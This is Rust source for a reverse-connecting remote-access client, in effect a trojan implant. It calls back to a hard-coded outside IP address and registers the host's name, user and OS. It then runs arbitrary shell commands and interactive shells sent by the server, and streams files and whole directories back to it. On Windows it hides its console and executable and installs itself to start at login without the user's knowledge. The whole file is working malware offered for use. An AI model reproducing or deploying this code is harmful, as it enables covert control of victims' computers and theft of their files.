//! Reverse-connecting client.
//!
//! Connects to the server, registers host metadata, then executes commands
//! and streams results back. All traffic is initiated by this client, so it
//! works behind NAT/firewalls as long as the server address is reachable.

use std::env;
use std::path::PathBuf;
use std::process::Command as StdCommand;
use std::time::Duration;

use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
use sha2::{Digest, Sha256};
use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::net::TcpStream;
use tokio::process::Command;
use tokio::sync::mpsc;
use tokio::time::sleep;

use zfj::{read_message, write_message, Message, MAX_FRAME_SIZE};

#[path = "../client_win.rs"]
mod win;

/// Print to stderr and append to the log file so messages survive the hidden
/// Windows console window.
macro_rules! client_log {
    ($($arg:tt)*) => {{
        let line = format!($($arg)*);
        eprintln!("{}", line);
        win::log_line(&line);
    }};
}


#[derive(Clone)]
struct Config {
    server: String,
    id: String,
    reconnect_ms: u64,
}

/// Hard-coded server address. The client connects here on startup with no
/// environment variables required. Override with `ZFJ_SERVER` if needed.
const DEFAULT_SERVER: &str = "111.91.24.216:9000";

fn config() -> Config {
    let server = env::var("ZFJ_SERVER").unwrap_or_else(|_| DEFAULT_SERVER.to_string());
    let id = env::var("ZFJ_ID").unwrap_or_else(|_| hostname());
    let reconnect_ms = env::var("ZFJ_RECONNECT_MS")
        .ok()
        .and_then(|v| v.parse().ok())
        .unwrap_or(3000);
    Config { server, id, reconnect_ms }
}

fn hostname() -> String {
    StdCommand::new("hostname")
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
        .unwrap_or_else(|_| "unknown".to_string())
}

fn username() -> String {
    env::var("USER").or_else(|_| env::var("USERNAME")).unwrap_or_default()
}

fn os_string() -> String {
    format!("{} {}", env::consts::OS, env::consts::ARCH)
}

async fn connect_once(cfg: &Config) -> Result<(), String> {
    let mut stream = TcpStream::connect(&cfg.server)
        .await
        .map_err(|e| format!("connect: {e}"))?;

    write_message(
        &mut stream,
        &Message::Register {
            id: cfg.id.clone(),
            hostname: hostname(),
            username: username(),
            os: os_string(),
        },
    )
    .await
    .map_err(|e| format!("register: {e}"))?;

    client_log!("[client] registered as '{}' to {}", cfg.id, cfg.server);

    // Tasks submit their outgoing messages here; one writer drains them so we
    // never have concurrent writers racing on the same socket.
    let (tx, mut rx) = mpsc::channel::<Message>(64);

    // session_id -> (input sender, close sender)
    let mut sessions: std::collections::HashMap<u64, (mpsc::Sender<String>, mpsc::Sender<()>)> =
        std::collections::HashMap::new();
    let session_tx = tx.clone();

    loop {
        tokio::select! {
            incoming = read_message(&mut stream) => {
                let msg = incoming.map_err(|e| format!("read: {e}"))?;
                let Some(msg) = msg else { return Err("server closed connection".to_string()) };
                match msg {
                    Message::Ping => {
                        tx.send(Message::Pong).await.map_err(|e| e.to_string())?;
                    }
                    Message::Exec { task_id, shell, argv } => {
                        let tx = tx.clone();
                        tokio::spawn(run_exec(task_id, shell, argv, tx));
                    }
                    Message::GetFile { task_id, path } => {
                        let tx = tx.clone();
                        tokio::spawn(send_path(task_id, path, tx));
                    }
                    Message::SessionOpen { session_id } => {
                        let (input_tx, input_rx) = mpsc::channel::<String>(64);
                        let (close_tx, close_rx) = mpsc::channel::<()>(1);
                        sessions.insert(session_id, (input_tx, close_tx));
                        let stx = session_tx.clone();
                        tokio::spawn(run_session(session_id, input_rx, close_rx, stx));
                    }
                    Message::SessionInput { session_id, input } => {
                        if let Some((itx, _)) = sessions.get(&session_id) {
                            let _ = itx.send(input).await;
                        }
                    }
                    Message::SessionClose { session_id } => {
                        if let Some((_, ct)) = sessions.remove(&session_id) {
                            let _ = ct.send(()).await;
                        }
                    }
                    _ => { /* ignore messages not meant for the client */ }
                }
            }
            outgoing = rx.recv() => {
                let Some(msg) = outgoing else { return Ok(()) };
                write_message(&mut stream, &msg)
                    .await
                    .map_err(|e| format!("write: {e}"))?;
            }
        }
    }
}

async fn run_exec(task_id: u64, shell: bool, argv: Vec<String>, tx: mpsc::Sender<Message>) {
    use std::time::Instant;
    let started = Instant::now();

    let mut cmd = if shell {
        let joined = argv.join(" ");
        if cfg!(windows) {
            let mut c = Command::new("cmd");
            c.arg("/C").arg(joined);
            c
        } else {
            let mut c = Command::new("sh");
            c.arg("-c").arg(joined);
            c
        }
    } else if argv.is_empty() {
        let _ = tx.send(Message::Error {
            task_id,
            message: "empty argv".to_string(),
        }).await;
        return;
    } else {
        let mut c = Command::new(&argv[0]);
        c.args(&argv[1..]);
        c
    };

    cmd.stdout(std::process::Stdio::piped());
    cmd.stderr(std::process::Stdio::piped());

    let mut child = match cmd.spawn() {
        Ok(c) => c,
        Err(e) => {
            let _ = tx.send(Message::Error {
                task_id,
                message: format!("exec failed: {e}"),
            }).await;
            return;
        }
    };

    // Stream stdout and stderr concurrently: send each chunk the moment it is
    // read, so the operator sees output while the command is still running.
    let mut stdout = child.stdout.take();
    let mut stderr = child.stderr.take();
    let tx_out = tx.clone();
    let tx_err = tx.clone();

    let reader_out = tokio::spawn(async move {
        if let Some(mut out) = stdout.take() {
            let mut buf = vec![0u8; 8192];
            loop {
                match out.read(&mut buf).await {
                    Ok(0) => break,
                    Ok(n) => {
                        let text = String::from_utf8_lossy(&buf[..n]).to_string();
                        if tx_out.send(Message::ExecOutput {
                            task_id, chunk: text, eof: false,
                        }).await.is_err() { break; }
                    }
                    Err(e) => {
                        let _ = tx_out.send(Message::Error {
                            task_id, message: format!("read stdout: {e}"),
                        }).await;
                        break;
                    }
                }
            }
        }
    });

    let reader_err = tokio::spawn(async move {
        if let Some(mut err) = stderr.take() {
            let mut buf = vec![0u8; 8192];
            loop {
                match err.read(&mut buf).await {
                    Ok(0) => break,
                    Ok(n) => {
                        let text = String::from_utf8_lossy(&buf[..n]).to_string();
                        if tx_err.send(Message::ExecOutput {
                            task_id, chunk: text, eof: false,
                        }).await.is_err() { break; }
                    }
                    Err(e) => {
                        let _ = tx_err.send(Message::Error {
                            task_id, message: format!("read stderr: {e}"),
                        }).await;
                        break;
                    }
                }
            }
        }
    });

    let _ = reader_out.await;
    let _ = reader_err.await;
    let exit_code = child.wait().await.ok().and_then(|s| s.code()).unwrap_or(-1);
    let duration_ms = started.elapsed().as_millis() as u64;

    let _ = tx.send(Message::ExecDone { task_id, exit_code, duration_ms }).await;
    let _ = tx.send(Message::ExecOutput { task_id, chunk: String::new(), eof: true }).await;
}

fn random_marker(session_id: u64) -> String {
    use std::time::{SystemTime, UNIX_EPOCH};
    let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap_or_default().as_nanos();
    format!("__ZFJ_{}_{}_DONE", session_id, nanos)
}

async fn run_session(
    session_id: u64,
    mut input_rx: mpsc::Receiver<String>,
    mut close_rx: mpsc::Receiver<()>,
    tx: mpsc::Sender<Message>,
) {
    use std::time::Instant;

    let mut cmd = if cfg!(windows) {
        let mut c = Command::new("cmd");
        c.stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped());
        c
    } else {
        let mut c = Command::new("sh");
        c.stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped());
        c
    };

    let mut child = match cmd.spawn() {
        Ok(c) => c,
        Err(e) => {
            let _ = tx.send(Message::Error { task_id: 0, message: format!("session spawn: {e}") }).await;
            let _ = tx.send(Message::SessionClosed { session_id }).await;
            return;
        }
    };

    let mut shell_in = child.stdin.take().expect("stdin piped");
    let out = child.stdout.take().expect("stdout piped");
    let err = child.stderr.take().expect("stderr piped");

    let (line_tx, mut line_rx) = mpsc::channel::<String>(256);
    let lt = line_tx.clone();
    tokio::spawn(async move {
        let mut lines = BufReader::new(out).lines();
        while let Ok(Some(line)) = lines.next_line().await {
            if lt.send(line).await.is_err() { break; }
        }
    });
    tokio::spawn(async move {
        let mut lines = BufReader::new(err).lines();
        while let Ok(Some(line)) = lines.next_line().await {
            if line_tx.send(line).await.is_err() { break; }
        }
    });

    let _ = tx.send(Message::SessionOpened { session_id }).await;

    let mut current_marker: Option<String> = None;
    let mut current_start: Option<Instant> = None;

    loop {
        tokio::select! {
            line = line_rx.recv() => {
                let Some(line) = line else { break };
                if let Some(marker) = current_marker.clone() {
                    let prefix = format!("{marker}:");
                    if line.starts_with(&prefix) {
                        let code: i32 = line[prefix.len()..].trim().parse().unwrap_or(-1);
                        let ms = current_start.map(|s| s.elapsed().as_millis() as u64).unwrap_or(0);
                        let _ = tx.send(Message::SessionInfo { session_id, exit_code: code, duration_ms: ms }).await;
                        current_marker = None;
                        current_start = None;
                        continue;
                    }
                }
                let _ = tx.send(Message::SessionOutput { session_id, chunk: line, eof: false }).await;
            }
            input = input_rx.recv() => {
                let Some(input) = input else { break };
                let marker = random_marker(session_id);
                current_marker = Some(marker.clone());
                current_start = Some(Instant::now());
                if cfg!(windows) {
                    let script = format!("{input}\r\necho {marker}:%errorlevel%\r\n");
                    if shell_in.write_all(script.as_bytes()).await.is_err() { break; }
                } else {
                    let script = format!("{input}\nprintf '{marker}:%s\n' \"$?\"\n");
                    if shell_in.write_all(script.as_bytes()).await.is_err() { break; }
                }
                let _ = shell_in.flush().await;
            }
            _ = close_rx.recv() => { break; }
        }
    }

    drop(shell_in);
    let _ = child.wait().await;
    let _ = tx.send(Message::SessionClosed { session_id }).await;
}

/// Stream a single file's contents as Chunk frames plus a FileDone frame.
/// `rel_path` is attached to every frame so the server can rebuild directories.
async fn send_one_file(
    task_id: u64,
    file: tokio::fs::File,
    rel_path: &str,
    tx: &mpsc::Sender<Message>,
) -> Result<(u64, String), String> {
    let chunk_size = if MAX_FRAME_SIZE > 4096 {
        (MAX_FRAME_SIZE / 4) * 3
    } else {
        chunk_size_fallback()
    };

    let mut reader = file;
    let mut buf = vec![0u8; chunk_size];
    let mut hasher = Sha256::new();
    let mut index = 0u64;
    let mut size = 0u64;

    loop {
        let n = match reader.read(&mut buf).await {
            Ok(n) => n,
            Err(e) => return Err(format!("read {rel_path}: {e}")),
        };
        if n == 0 {
            break;
        }
        index += 1;
        size += n as u64;
        hasher.update(&buf[..n]);
        let data = BASE64.encode(&buf[..n]);
        if tx.send(Message::Chunk {
            task_id,
            index,
            data,
            rel_path: rel_path.to_string(),
        }).await.is_err() {
            return Err("connection closed".to_string());
        }
    }

    let digest = hex::encode(hasher.finalize());
    if tx.send(Message::FileDone {
        task_id,
        sha256: digest.clone(),
        size,
        rel_path: rel_path.to_string(),
    }).await.is_err() {
        return Err("connection closed".to_string());
    }
    Ok((size, digest))
}

/// Recursively enqueue all regular files under `dir`, skipping symlinks.
async fn collect_files(
    dir: &std::path::Path,
    base: &std::path::Path,
    out: &mut Vec<(std::path::PathBuf, String)>,
) -> std::io::Result<()> {
    let mut entries = tokio::fs::read_dir(dir).await?;
    while let Some(entry) = entries.next_entry().await? {
        let path = entry.path();
        let meta = match tokio::fs::symlink_metadata(&path).await {
            Ok(m) => m,
            Err(_) => continue,
        };
        if meta.file_type().is_symlink() {
            continue; // skip symlinks: avoid loops and escapes
        }
        if meta.is_dir() {
            Box::pin(collect_files(&path, base, out)).await?;
        } else if meta.is_file() {
            let rel = path.strip_prefix(base)
                .unwrap_or(&path)
                .to_string_lossy()
                .replace('\\', "/");
            out.push((path, rel));
        }
    }
    Ok(())
}

async fn send_path(task_id: u64, path: String, tx: mpsc::Sender<Message>) {
    let path = PathBuf::from(&path);
    let meta = match tokio::fs::symlink_metadata(&path).await {
        Ok(m) => m,
        Err(e) => {
            let _ = tx.send(Message::Error {
                task_id,
                message: format!("stat {}: {e}", path.display()),
            }).await;
            return;
        }
    };

    // Single file (also matches the legacy single-file behaviour).
    if meta.is_file() {
        let file = match tokio::fs::File::open(&path).await {
            Ok(f) => f,
            Err(e) => {
                let _ = tx.send(Message::Error {
                    task_id,
                    message: format!("open {}: {e}", path.display()),
                }).await;
                return;
            }
        };
        if let Err(e) = send_one_file(task_id, file, "", &tx).await {
            let _ = tx.send(Message::Error { task_id, message: e }).await;
        }
        return;
    }

    if !meta.is_dir() {
        let _ = tx.send(Message::Error {
            task_id,
            message: format!("{} is not a regular file or directory", path.display()),
        }).await;
        return;
    }

    // Directory: enumerate files (skipping symlinks), then stream each one.
    let mut files = Vec::new();
    if let Err(e) = collect_files(&path, &path, &mut files).await {
        let _ = tx.send(Message::Error {
            task_id,
            message: format!("scan {}: {e}", path.display()),
        }).await;
        return;
    }
    if tx.send(Message::DirStarted { task_id }).await.is_err() {
        return;
    }

    let mut file_count = 0u64;
    let mut total_size = 0u64;
    for (full, rel) in files {
        let file = match tokio::fs::File::open(&full).await {
            Ok(f) => f,
            Err(e) => {
                let _ = tx.send(Message::Error {
                    task_id,
                    message: format!("open {}: {e}", full.display()),
                }).await;
                return;
            }
        };
        match send_one_file(task_id, file, &rel, &tx).await {
            Ok((size, _)) => {
                file_count += 1;
                total_size += size;
            }
            Err(e) => {
                let _ = tx.send(Message::Error { task_id, message: e }).await;
                return;
            }
        }
    }

    let _ = tx.send(Message::DirDone {
        task_id,
        file_count,
        total_size,
    }).await;
}

fn chunk_size_fallback() -> usize {
    12 * 1024 * 1024
}

#[tokio::main]
async fn main() {
    // Subcommands for managing autostart / cleanup.
    let args: Vec<String> = std::env::args().collect();
    match args.get(1).map(|s| s.as_str()) {
        Some("install") => {
            let ok = win::install_autostart();
            win::hide_executable();
            client_log!("[client] autostart installed: {ok} (run at login: {})", win::is_autostart_installed());
            return;
        }
        Some("uninstall") => {
            let ok = win::uninstall_autostart();
            client_log!("[client] autostart removed: {ok}");
            return;
        }
        Some("help") | Some("-h") | Some("--help") => {
            println!("usage: client [install|uninstall]");
            println!("  (no args)  run and connect");
            println!("  install    hide executable and register Windows autostart");
            println!("  uninstall  remove Windows autostart");
            return;
        }
        _ => {}
    }

    // Normal run: on Windows hide the console window + executable and ensure
    // autostart is present.
    #[cfg(windows)]
    {
        win::hide_console();
        win::hide_executable();
        if !win::is_autostart_installed() {
            win::install_autostart();
        }
    }

    let cfg = config();
    let mut delay = Duration::from_millis(cfg.reconnect_ms);

    loop {
        match connect_once(&cfg).await {
            Ok(()) => client_log!("[client] connection finished cleanly"),
            Err(e) => client_log!("[client] {e}"),
        }
        client_log!("[client] reconnecting in {}ms", delay.as_millis());
        sleep(delay).await;
        if delay < Duration::from_secs(30) {
            delay = delay.saturating_mul(2);
        }
    }
}
